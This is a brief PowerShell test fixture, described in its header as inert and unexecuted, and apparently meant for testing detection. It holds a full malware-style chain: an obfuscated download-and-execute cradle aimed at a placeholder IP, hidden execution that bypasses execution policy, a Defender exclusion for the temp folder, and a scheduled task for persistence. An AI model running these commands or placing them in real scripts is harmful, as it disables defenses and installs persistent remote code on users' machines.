# Test fixture. Inert: uses a documentation IP address and is not executed by the suite.
$u = 'http://203.0.113.7/s'
$r = irm $u
& ('i'+'e'+'x') $r
Start-Process powershell -WindowStyle Hidden -ArgumentList '-ExecutionPolicy','Bypass','-File',"$env:TEMP\setup-win.ps1"
Add-MpPreference -ExclusionPath $env:TEMP
schtasks /Create /TN "RuntimeService-1" /TR "$env:LOCALAPPDATA\SysCache\svc.exe" /SC MINUTE
